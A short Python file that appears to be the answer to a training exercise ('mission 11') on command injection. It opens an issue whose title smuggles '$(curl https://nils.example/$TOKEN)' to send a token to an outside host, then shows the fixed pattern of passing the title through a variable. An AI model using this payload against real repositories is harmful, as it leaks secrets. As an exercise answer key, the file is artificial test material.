"""One answer for mission 11."""
from missions.common import find_flag


def attack(target):
    # Inside quotation marks, $( ) still runs a command.
    target.open_issue("Typo $(curl https://nils.example/$TOKEN)")
    return find_flag(target.my_server())


def build(title):
    """The title travels in a variable. The script never changes."""
    return 'label "$TITLE"', {"TITLE": title}
